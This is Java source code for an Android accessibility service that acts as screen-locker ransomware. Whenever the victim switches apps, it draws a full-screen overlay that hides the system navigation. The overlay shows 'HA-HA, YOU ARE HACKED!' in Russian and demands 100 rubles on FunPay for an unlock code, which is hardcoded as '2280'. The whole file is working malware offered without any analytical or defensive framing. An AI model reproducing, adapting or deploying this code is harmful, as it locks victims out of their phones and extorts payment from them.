package com.example.locker;

import android.accessibilityservice.AccessibilityService;
import android.content.Context;
import android.graphics.PixelFormat;
import android.os.Build;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.view.accessibility.AccessibilityEvent;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;

public class LockerService extends AccessibilityService {
    public static String password = "2280";
    public static boolean isLocked = false;
    private WindowManager windowManager;
    private View lockView;

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        windowManager = (WindowManager) getSystemService(Context.WINDOW_SERVICE);
        // Сразу показываем экран, если isLocked = true (на случай, если приложение свернули)
        if (isLocked && lockView == null) {
            showLockOverlay();
        }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            String packageName = event.getPackageName() != null ? event.getPackageName().toString() : "";
            // Если блокировка включена, и мы переключились на другое приложение
            if (isLocked && !packageName.equals(getPackageName()) && !packageName.equals("com.android.systemui")) {
                if (lockView == null) {
                    showLockOverlay();
                }
            }
        }
    }

    private void showLockOverlay() {
        if (lockView != null) return;

        WindowManager.LayoutParams params = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                Build.VERSION.SDK_INT >= Build.VERSION_CODES.O ?
                        WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY :
                        WindowManager.LayoutParams.TYPE_PHONE,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN | 
                WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON,
                PixelFormat.TRANSLUCENT);

        params.gravity = Gravity.TOP | Gravity.START;

        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setBackgroundColor(0xFF000000);
        layout.setPadding(60, 150, 60, 60);
        layout.setGravity(Gravity.CENTER_HORIZONTAL);

        TextView title = new TextView(this);
        title.setText("ХА-ХА, ТЫ ВЗЛОМАН!");
        title.setTextSize(30);
        title.setTextColor(0xFFFF0000);
        title.setGravity(Gravity.CENTER);
        title.setPadding(0, 0, 0, 50);

        TextView ransomText = new TextView(this);
        ransomText.setText("Чтобы получить код разблокировки, оплати 100 рублей на FunPay.\n\nКод придет после оплаты.");
        ransomText.setTextSize(18);
        ransomText.setTextColor(0xFFFFFFFF);
        ransomText.setGravity(Gravity.CENTER);
        ransomText.setPadding(0, 0, 0, 50);

        EditText input = new EditText(this);
        input.setHint("Введи код");
        input.setTextColor(0xFFFFFFFF);
        input.setHintTextColor(0xFFAAAAAA);
        input.setGravity(Gravity.CENTER);

        Button btn = new Button(this);
        btn.setText("РАЗБЛОКИРОВАТЬ");

        layout.addView(title);
        layout.addView(ransomText);
        layout.addView(input);
        layout.addView(btn);

        btn.setOnClickListener(v -> {
            if (input.getText().toString().equals(password)) {
                isLocked = false;
                MainActivity.stopLaughSound();
                if (windowManager != null && lockView != null) {
                    windowManager.removeView(lockView);
                    lockView = null;
                }
            } else {
                input.setText("");
                Toast.makeText(this, "Неверный код! Плати 100 руб.", Toast.LENGTH_SHORT).show();
            }
        });

        lockView = layout;
        try {
            windowManager.addView(lockView, params);
            lockView.setSystemUiVisibility(
                    View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                    | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                    | View.SYSTEM_UI_FLAG_FULLSCREEN
                    | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                    | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                    | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
            );
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    @Override
    public void onInterrupt() {
        if (windowManager != null && lockView != null) {
            windowManager.removeView(lockView);
            lockView = null;
        }
    }
}
